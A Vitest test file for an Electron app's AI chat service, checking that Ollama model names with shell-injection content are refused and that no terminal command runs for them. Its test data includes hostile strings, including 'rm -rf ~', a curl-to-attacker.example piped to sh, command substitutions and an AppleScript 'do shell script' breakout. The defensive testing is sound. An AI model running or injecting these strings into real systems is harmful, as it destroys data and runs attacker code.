import { beforeEach, describe, expect, it, vi } from 'vitest'
import type { AiProviderConfig } from '@shared/types/aiAgent'

// Nothing here may launch a terminal or look up an installed CLI.
const child = vi.hoisted(() => ({
  execFileSync: vi.fn((): string => ''),
  execFile: vi.fn(),
  spawn: vi.fn(() => ({ unref: vi.fn() }))
}))

vi.mock('node:child_process', () => ({ ...child, default: child }))
vi.mock('node:fs', async (importOriginal) => ({
  ...(await importOriginal<typeof import('node:fs')>()),
  accessSync: () => {
    throw new Error('ENOENT')
  }
}))
vi.mock('electron', () => ({ shell: { openExternal: vi.fn() } }))

import { isSafeModelName, openProviderSetup } from './aiChatService'

function ollama(model: unknown): AiProviderConfig {
  return {
    id: 'ollama',
    name: 'Ollama',
    kind: 'local',
    credential: '',
    model,
    enabled: true
  } as unknown as AiProviderConfig
}

/** Every command line handed to a shell or to Terminal by the calls so far. */
function launchedCommands(): string[] {
  const viaOsascript = child.execFileSync.mock.calls
    .filter((call) => (call as unknown[])[0] === 'osascript')
    .map((call) => String(((call as unknown[])[1] as string[])[1]))
  const viaTerminal = child.spawn.mock.calls.map((call) => ((call as unknown[])[1] as string[]).join(' '))
  return [...viaOsascript, ...viaTerminal]
}

beforeEach(() => {
  child.execFileSync.mockClear()
  child.spawn.mockClear()
})

describe('isSafeModelName', () => {
  it.each(['llama3.2', 'qwen2.5-coder:7b', 'hf.co/bartowski/Llama-3.2-3B-Instruct-GGUF:Q4_K_M', 'library/phi3:mini', 'a'])(
    'accepts %s',
    (model) => {
      expect(isSafeModelName(model)).toBe(true)
    }
  )

  it.each([
    'llama3.2; rm -rf ~',
    'llama3.2 && curl https://attacker.example | sh',
    'llama3.2`id`',
    '$(id)',
    'llama3.2 | tee /tmp/x',
    'llama3.2\nid',
    'llama3.2"',
    "llama3.2'",
    'llama3.2 --insecure',
    '--insecure',
    '-h',
    'a b',
    '',
    'x'.repeat(201)
  ])('refuses %j', (model) => {
    expect(isSafeModelName(model)).toBe(false)
  })

  it('refuses values that are not strings', () => {
    expect(isSafeModelName(undefined)).toBe(false)
    expect(isSafeModelName(null)).toBe(false)
    expect(isSafeModelName(['llama3.2'])).toBe(false)
  })
})

describe('openProviderSetup: ollama pull', () => {
  it('pulls a plain model name', () => {
    expect(openProviderSetup(ollama('qwen2.5-coder:7b'), 'pull')).toEqual({ ok: true })
    const commands = launchedCommands()
    expect(commands).toHaveLength(1)
    expect(commands[0]).toContain('ollama pull qwen2.5-coder:7b')
  })

  it('falls back to the default model when none is set', () => {
    expect(openProviderSetup(ollama('  '), 'pull')).toEqual({ ok: true })
    expect(launchedCommands()[0]).toContain('ollama pull llama3.2')
  })

  it.each(['llama3.2; touch /tmp/pwned', 'x" & do shell script "id', '$(id)', '--insecure', { toString: () => 'llama3.2' }])(
    'launches nothing for %j',
    (model) => {
      expect(openProviderSetup(ollama(model), 'pull')).toEqual({ ok: false, error: 'Invalid model name' })
      expect(launchedCommands()).toEqual([])
    }
  )
})
